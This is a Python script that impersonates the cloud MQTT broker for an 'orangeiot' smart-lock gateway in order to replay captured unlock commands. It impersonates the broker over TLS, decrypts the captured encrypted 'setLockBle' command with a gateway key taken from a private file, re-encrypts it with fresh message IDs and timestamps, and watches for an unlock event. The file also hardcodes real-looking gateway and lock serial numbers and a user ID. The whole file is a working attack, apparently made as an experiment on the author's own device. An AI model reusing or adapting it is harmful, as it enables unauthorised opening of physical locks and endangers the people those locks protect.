#!/usr/bin/env python3
import argparse
import base64
import json
import os
import random
import socket
import ssl
import struct
import subprocess
import tempfile
import threading
import time


GATEWAY_SN = "2T5C244110330"
LOCK_SN = "61A2243910501"
CALL_TOPIC = f"/orangeiot/{GATEWAY_SN}/call"
EVENT_TOPIC = f"/orangeiot/{GATEWAY_SN}/event"
REPLY_TOPIC = f"/orangeiot/{GATEWAY_SN}/reply"

CAPTURED_QUERY_PARTS_ATTR = {
    "func": "queryPartsAttr",
    "msgId": 525447318,
    "userId": "6839a614949c5e2129e1f118",
    "wfId": GATEWAY_SN,
    "params": {
        "sn": LOCK_SN,
        "model": "B6100",
        "mac": "C071AA10039E",
    },
    "clientId": "app:6839a614949c5e2129e1f118",
    "timestamp": "1776555960",
    "topicName": CALL_TOPIC,
}

CAPTURED_SET_LOCK_BLE = {
    "func": "setLockBle",
    "userId": "6839a614949c5e2129e1f118",
    "msgId": "1354185607",
    "wfId": GATEWAY_SN,
    "versionType": "",
    "tenant": None,
    "timestamp": "1776555960",
    "encrypt": (
        "D2w4uVJ4wdbuM3lk8TgI3wS50ABXVhPwfs6PytS04lJMk7Gc10jmgcxHEzpJgA9XK6+5nlerzBVGqPjFP7d4"
        "rMRfX0DqjEjassqkmbwMPtWZQl+hde+SwbBaSegNiVHxDoanet8iG/wqB4h2A4RJuhnJOZVNUO5vSaMed2dHE"
        "5VK1OKvtYmIxiZmmN7mgnZyxt6092HPrMzN0V1LwsPfJh3snKLQ5pIHx2uw7uWs4/injaXdni6IBFd6eayP"
        "2UlSi4KXmZoSwu1xFeQcpFEJ1JeqT0vhuSeFfFq2gn2XvMV6EP8Zjh6EfoxvJxEU8nAw"
    ),
    "clientId": "app:6839a614949c5e2129e1f118",
}


def gateway_key_from_private(path):
    with open(path, "r", encoding="utf-8") as handle:
        data = json.load(handle)
    for device in data["data"]["wifiList"]:
        if device.get("deviceType") == "GATEWAY":
            return bytes.fromhex(device["password1"] + device["password2"])
    raise ValueError(f"no GATEWAY password fields found in {path}")


def openssl_aes_128_ecb(data, key, decrypt):
    with tempfile.NamedTemporaryFile(delete=False) as input_file:
        input_file.write(data)
        input_path = input_file.name
    with tempfile.NamedTemporaryFile(delete=False) as output_file:
        output_path = output_file.name

    try:
        command = [
            "openssl",
            "enc",
            "-aes-128-ecb",
            "-nopad",
            "-nosalt",
            "-K",
            key.hex(),
            "-in",
            input_path,
            "-out",
            output_path,
        ]
        if decrypt:
            command.insert(3, "-d")
        subprocess.run(command, check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        with open(output_path, "rb") as handle:
            return handle.read()
    finally:
        for path in (input_path, output_path):
            try:
                os.unlink(path)
            except OSError:
                pass


def decrypt_set_lock_ble(command, gateway_key):
    ciphertext = base64.b64decode(command["encrypt"], validate=True)
    plaintext = openssl_aes_128_ecb(ciphertext, gateway_key, decrypt=True).rstrip(b"\x00\t\r\n ")
    return json.loads(plaintext.decode("utf-8"))


def encrypt_set_lock_ble(inner, gateway_key, target_len=None):
    plaintext = json.dumps(inner, separators=(",", ":"), ensure_ascii=False).encode("utf-8")
    if target_len is None:
        target_len = ((len(plaintext) + 15) // 16) * 16
    if len(plaintext) > target_len:
        raise ValueError(f"setLockBle plaintext grew beyond captured length: {len(plaintext)} > {target_len}")
    plaintext = plaintext + (b"\t" * (target_len - len(plaintext)))
    ciphertext = openssl_aes_128_ecb(plaintext, gateway_key, decrypt=False)
    return base64.b64encode(ciphertext).decode()


def describe_set_lock_ble(command, gateway_key):
    if not gateway_key:
        return None
    try:
        inner = decrypt_set_lock_ble(command, gateway_key)
    except Exception as exc:
        return f"decrypt failed: {exc}"
    params = inner.get("params") if isinstance(inner.get("params"), dict) else {}
    offline_pwd = params.get("offlinePwd")
    offline_pwd_summary = f"len={len(str(offline_pwd))}" if offline_pwd is not None else None
    return (
        f"inner msgId={inner.get('msgId')} timestamp={inner.get('timestamp')} "
        f"dooropt={params.get('dooropt')} userNumberId={params.get('userNumberId')} "
        f"offlinePwd={offline_pwd_summary}"
    )


def load_capture_from_log(path, index):
    query_payloads = []
    command_payloads = []

    with open(path, "r", encoding="utf-8", errors="replace") as handle:
        for line in handle:
            if "payload_text:" in line:
                text = line.split("payload_text:", 1)[1].strip().rstrip("\x00")
            elif "json:" in line:
                text = line.split("json:", 1)[1].strip().rstrip("\x00")
            else:
                continue
            if not text.startswith("{"):
                continue
            try:
                data = json.loads(text)
            except json.JSONDecodeError:
                continue
            if data.get("func") == "queryPartsAttr" and "params" in data:
                query_payloads.append(data)
            elif data.get("func") == "setLockBle" and data.get("encrypt"):
                base64.b64decode(data["encrypt"], validate=True)
                command_payloads.append(data)

    if not command_payloads:
        raise ValueError(f"no setLockBle command payloads found in {path}")

    command = command_payloads[index]
    query = query_payloads[-1] if query_payloads else dict(CAPTURED_QUERY_PARTS_ATTR)
    print(
        f"loaded capture from {path}: setLockBle index={index} "
        f"msgId={command.get('msgId')} timestamp={command.get('timestamp')} "
        f"query_msgId={query.get('msgId')}",
        flush=True,
    )
    return query, command


def now():
    return time.strftime("%H:%M:%S")


def read_exact(conn, size):
    data = bytearray()
    while len(data) < size:
        chunk = conn.recv(size - len(data))
        if not chunk:
            break
        data.extend(chunk)
    return bytes(data)


def read_remaining_length(conn):
    multiplier = 1
    value = 0
    while True:
        encoded = conn.recv(1)
        if not encoded:
            return None
        byte = encoded[0]
        value += (byte & 127) * multiplier
        if (byte & 128) == 0:
            return value
        multiplier *= 128
        if multiplier > 128 * 128 * 128:
            raise ValueError("malformed MQTT remaining length")


def encode_remaining_length(value):
    encoded = bytearray()
    while True:
        byte = value % 128
        value //= 128
        if value > 0:
            byte |= 128
        encoded.append(byte)
        if value == 0:
            return bytes(encoded)


def mqtt_utf8(value):
    encoded = value.encode("utf-8")
    return struct.pack("!H", len(encoded)) + encoded


def parse_mqtt_utf8(buf, offset):
    if offset + 2 > len(buf):
        return None, offset
    size = struct.unpack("!H", buf[offset : offset + 2])[0]
    offset += 2
    return buf[offset : offset + size].decode("utf-8", errors="replace"), offset + size


def read_mqtt_packet(conn):
    first = conn.recv(1)
    if not first:
        return None
    packet_type = first[0] >> 4
    flags = first[0] & 0x0F
    remaining = read_remaining_length(conn)
    if remaining is None:
        return None
    return packet_type, flags, read_exact(conn, remaining)


def mqtt_packet(packet_type, flags, payload=b""):
    return bytes([(packet_type << 4) | flags]) + encode_remaining_length(len(payload)) + payload


def parse_connect(payload):
    offset = 0
    protocol, offset = parse_mqtt_utf8(payload, offset)
    level = payload[offset]
    flags = payload[offset + 1]
    keepalive = struct.unpack("!H", payload[offset + 2 : offset + 4])[0]
    offset += 4
    client_id, offset = parse_mqtt_utf8(payload, offset)
    username = None
    if flags & 0x80:
        username, offset = parse_mqtt_utf8(payload, offset)
    return protocol, level, keepalive, client_id, username


def parse_subscribe(payload):
    packet_id = struct.unpack("!H", payload[:2])[0]
    offset = 2
    topics = []
    while offset < len(payload):
        topic, offset = parse_mqtt_utf8(payload, offset)
        qos = payload[offset]
        offset += 1
        topics.append((topic, qos))
    return packet_id, topics


def parse_publish(flags, payload):
    topic, offset = parse_mqtt_utf8(payload, 0)
    qos = (flags >> 1) & 0x03
    packet_id = None
    if qos:
        packet_id = struct.unpack("!H", payload[offset : offset + 2])[0]
        offset += 2
    body = payload[offset:]
    text = body.decode("utf-8", errors="replace").rstrip("\x00")
    return topic, qos, packet_id, text


def send_packet(conn, send_lock, packet):
    with send_lock:
        conn.sendall(packet)


def publish(conn, send_lock, topic, payload, qos=0, packet_id=1):
    body = mqtt_utf8(topic)
    flags = 0
    if qos == 1:
        flags = 0x2
        body += struct.pack("!H", packet_id)
    body += payload
    send_packet(conn, send_lock, mqtt_packet(3, flags, body))


def json_payload(value):
    return json.dumps(value, separators=(",", ":"), ensure_ascii=False).encode("utf-8")


def parse_json_payload(text):
    try:
        return json.loads(text)
    except json.JSONDecodeError:
        return None


def make_event_response(event):
    response = {
        "msgtype": "eventResponse",
        "func": event.get("func"),
        "msgId": event.get("msgId"),
        "eventtype": event.get("eventtype"),
        "time": str(int(time.time())),
        "result": 1,
    }

    func = event.get("func")
    if func == "checkParts":
        response["timestamp"] = response.pop("time")
        response["returnData"] = [{"_id": "local-replay", "wifiSN": LOCK_SN}]
    elif func in {"recordCheck", "partsRecordCheck"}:
        response["returnData"] = {
            "lastRecord": str(int(time.time())),
            "timevalue": str(int(time.time())),
        }
        if event.get("esn"):
            response["esn"] = event["esn"]

    return response


def make_report_random_code():
    return {
        "msgtype": "encryptevent",
        "func": "reportRandomCode",
        "msgId": random.randint(1, 999999999),
        "timestamp": str(int(time.time())),
        "result": 1,
        "eventparams": {},
    }


def make_replay_payloads(fresh_outer, captured_query, captured_command, gateway_key):
    query = dict(captured_query)
    command = dict(captured_command)

    if fresh_outer:
        timestamp = str(int(time.time()))
        query_msg_id = random.randint(100000000, 1999999999)
        command_msg_id = random.randint(100000000, 1999999999)
        query["timestamp"] = timestamp
        query["msgId"] = query_msg_id
        command["timestamp"] = timestamp
        command["msgId"] = str(command_msg_id)

        if gateway_key:
            inner = decrypt_set_lock_ble(captured_command, gateway_key)
            captured_len = len(base64.b64decode(captured_command["encrypt"], validate=True))
            inner["timestamp"] = timestamp
            inner["msgId"] = command_msg_id
            inner["userId"] = command.get("userId", inner.get("userId"))
            inner["wfId"] = command.get("wfId", inner.get("wfId"))
            inner["esn"] = LOCK_SN
            command["encrypt"] = encrypt_set_lock_ble(inner, gateway_key, captured_len)
        else:
            print(
                f"[{now()}] warning: --fresh-outer used without gateway key; keeping old setLockBle encrypt",
                flush=True,
            )

    return query, command


def send_captured_commands(
    conn,
    delay,
    skip_query,
    wait_for_query_reply,
    query_ok_seen,
    command_reply_seen,
    unlock_event_seen,
    fresh_outer,
    wait_startup_complete,
    startup_complete_seen,
    send_lock,
    captured_query,
    captured_command,
    gateway_key,
):
    query, command = make_replay_payloads(fresh_outer, captured_query, captured_command, gateway_key)

    time.sleep(delay)
    if wait_startup_complete:
        if startup_complete_seen.wait(timeout=45):
            print(f"[{now()}] observed startup keyListBle c; starting replay", flush=True)
        else:
            print(f"[{now()}] startup completion timeout; starting replay anyway", flush=True)

    if not skip_query:
        print(
            f"[{now()}] replay -> gateway queryPartsAttr msgId={query['msgId']} timestamp={query['timestamp']}",
            flush=True,
        )
        publish(conn, send_lock, CALL_TOPIC, json_payload(query))
        if wait_for_query_reply:
            if query_ok_seen.wait(timeout=8):
                print(f"[{now()}] observed queryPartsAttr code=200; sending command", flush=True)
            else:
                print(f"[{now()}] queryPartsAttr code=200 timeout; sending command anyway", flush=True)
        else:
            time.sleep(1.0)
    inner_summary = describe_set_lock_ble(command, gateway_key)
    if inner_summary:
        print(
            f"[{now()}] replay -> gateway setLockBle encrypted "
            f"outer msgId={command['msgId']} timestamp={command['timestamp']} {inner_summary}",
            flush=True,
        )
    else:
        print(
            f"[{now()}] replay -> gateway setLockBle captured encrypt "
            f"msgId={command['msgId']} timestamp={command['timestamp']}",
            flush=True,
        )
    publish(conn, send_lock, CALL_TOPIC, json_payload(command))
    if command_reply_seen.wait(timeout=12):
        if unlock_event_seen.wait(timeout=8):
            print(f"[{now()}] observed unlock event after setLockBle", flush=True)
        else:
            print(f"[{now()}] setLockBle reply seen, but unlock event timeout", flush=True)
    else:
        print(f"[{now()}] setLockBle reply timeout; gateway stayed silent after replay", flush=True)


def handle_client(raw_conn, addr, context, args):
    print(f"[{now()}] tcp accepted from {addr[0]}:{addr[1]}", flush=True)
    conn = context.wrap_socket(raw_conn, server_side=True)
    print(f"[{now()}] tls ok cipher={conn.cipher()} version={conn.version()}", flush=True)
    replay_started = False
    query_ok_seen = threading.Event()
    command_reply_seen = threading.Event()
    unlock_event_seen = threading.Event()
    startup_complete_seen = threading.Event()
    random_code_sent = False
    send_lock = threading.Lock()

    while True:
        packet = read_mqtt_packet(conn)
        if packet is None:
            print(f"[{now()}] connection closed", flush=True)
            return

        packet_type, flags, payload = packet
        if packet_type == 1:
            protocol, level, keepalive, client_id, username = parse_connect(payload)
            print(
                f"[{now()}] gateway CONNECT protocol={protocol} level={level} "
                f"client_id={client_id} username={username} keepalive={keepalive}",
                flush=True,
            )
            send_packet(conn, send_lock, b"\x20\x02\x00\x00")
        elif packet_type == 8:
            packet_id, topics = parse_subscribe(payload)
            print(f"[{now()}] gateway SUBSCRIBE id={packet_id} topics={topics}", flush=True)
            granted = bytes([qos for _topic, qos in topics])
            send_packet(conn, send_lock, mqtt_packet(9, 0, struct.pack("!H", packet_id) + granted))
            if not replay_started and any(topic == CALL_TOPIC for topic, _qos in topics):
                replay_started = True
                threading.Thread(
                    target=send_captured_commands,
                    args=(
                        conn,
                        args.delay,
                        args.skip_query,
                        args.wait_query_reply,
                        query_ok_seen,
                        command_reply_seen,
                        unlock_event_seen,
                        args.fresh_outer,
                        args.wait_startup_complete,
                        startup_complete_seen,
                        send_lock,
                        args.captured_query,
                        args.captured_command,
                        args.gateway_key,
                    ),
                    daemon=True,
                ).start()
        elif packet_type == 3:
            topic, qos, packet_id, text = parse_publish(flags, payload)
            print(f"[{now()}] gateway PUBLISH topic={topic} qos={qos} id={packet_id} payload={text}", flush=True)
            data = parse_json_payload(text)
            if qos == 1 and packet_id is not None:
                send_packet(conn, send_lock, mqtt_packet(4, 0, struct.pack("!H", packet_id)))
            if args.respond_random_code and topic.endswith("/encreport") and not random_code_sent:
                random_code_sent = True
                response = make_report_random_code()
                print(
                    f"[{now()}] replay -> gateway reportRandomCode msgId={response['msgId']} "
                    f"timestamp={response['timestamp']}",
                    flush=True,
                )
                publish(conn, send_lock, CALL_TOPIC, json_payload(response))
            if data and topic == REPLY_TOPIC and data.get("func") == "queryPartsAttr":
                code = data.get("code")
                print(f"[{now()}] queryPartsAttr reply code={code}", flush=True)
                if code == 200:
                    query_ok_seen.set()
            if data and topic == REPLY_TOPIC and data.get("func") == "setLockBle":
                print(
                    f"[{now()}] setLockBle reply code={data.get('code')} "
                    f"params={data.get('params')}",
                    flush=True,
                )
                command_reply_seen.set()
            if data and topic == EVENT_TOPIC and data.get("func") == "opeBle":
                print(
                    f"[{now()}] opeBle event params={data.get('eventparams')}",
                    flush=True,
                )
                eventparams = data.get("eventparams")
                if isinstance(eventparams, dict) and eventparams.get("eventCode") == 2:
                    unlock_event_seen.set()
            startup_complete = (
                data
                and topic == EVENT_TOPIC
                and data.get("func") == "keyListBle"
                and isinstance(data.get("eventparams"), dict)
                and "c" in data["eventparams"]
            )
            if args.respond_events and data and topic == EVENT_TOPIC and data.get("msgtype") == "event":
                response = make_event_response(data)
                print(
                    f"[{now()}] replay -> gateway eventResponse func={response.get('func')} "
                    f"msgId={response.get('msgId')}",
                    flush=True,
                )
                publish(conn, send_lock, CALL_TOPIC, json_payload(response))
            if (
                startup_complete
            ):
                print(f"[{now()}] observed startup keyListBle c", flush=True)
                startup_complete_seen.set()
        elif packet_type == 12:
            print(f"[{now()}] gateway PINGREQ", flush=True)
            send_packet(conn, send_lock, mqtt_packet(13, 0))
            print(f"[{now()}] replay -> gateway PINGRESP", flush=True)
        elif packet_type == 14:
            print(f"[{now()}] gateway DISCONNECT", flush=True)
            return
        else:
            print(f"[{now()}] gateway packet type={packet_type} flags=0x{flags:x} payload={payload.hex()}", flush=True)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="0.0.0.0")
    parser.add_argument("--port", type=int, default=48890)
    parser.add_argument("--cert", required=True)
    parser.add_argument("--key", required=True)
    parser.add_argument("--delay", type=float, default=3.0)
    parser.add_argument("--skip-query", action="store_true")
    parser.add_argument(
        "--fresh-outer",
        action="store_true",
        help="replace outer and decrypted inner msgId/timestamp when --private-wifilist is available",
    )
    parser.add_argument(
        "--private-wifilist",
        default="private/cloud-wifilist-sensitive.json",
        help="private cloud wifiList JSON with gateway password1/password2 for setLockBle AES-128-ECB",
    )
    parser.add_argument("--mitm-log", help="load captured queryPartsAttr/setLockBle payloads from tls_mqtt_probe log")
    parser.add_argument(
        "--capture-index",
        type=int,
        default=-1,
        help="setLockBle command index from --mitm-log, Python-style; default -1 means latest",
    )
    parser.add_argument("--wait-query-reply", action="store_true", help="wait for queryPartsAttr response before setLockBle")
    parser.add_argument(
        "--wait-startup-complete",
        action="store_true",
        help="wait until gateway publishes startup keyListBle event with c before replay",
    )
    parser.add_argument(
        "--respond-events",
        action="store_true",
        help="send cloud-like eventResponse messages for gateway /event publishes",
    )
    parser.add_argument(
        "--respond-random-code",
        action="store_true",
        help="send cloud-like reportRandomCode after first gateway encreport",
    )
    args = parser.parse_args()
    if args.private_wifilist and os.path.exists(args.private_wifilist):
        args.gateway_key = gateway_key_from_private(args.private_wifilist)
        print(f"loaded gateway setLockBle key from {args.private_wifilist}", flush=True)
    else:
        args.gateway_key = None
        print(f"gateway key unavailable; {args.private_wifilist} not found", flush=True)

    if args.mitm_log:
        args.captured_query, args.captured_command = load_capture_from_log(args.mitm_log, args.capture_index)
    else:
        args.captured_query = CAPTURED_QUERY_PARTS_ATTR
        args.captured_command = CAPTURED_SET_LOCK_BLE
    summary = describe_set_lock_ble(args.captured_command, args.gateway_key)
    if summary:
        print(f"captured setLockBle decrypt: {summary}", flush=True)

    context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    context.load_cert_chain(args.cert, args.key)

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind((args.host, args.port))
    sock.listen(5)
    print(f"listening on {args.host}:{args.port} replay experiment", flush=True)

    while True:
        conn, addr = sock.accept()
        threading.Thread(target=handle_client, args=(conn, addr, context, args), daemon=True).start()


if __name__ == "__main__":
    main()
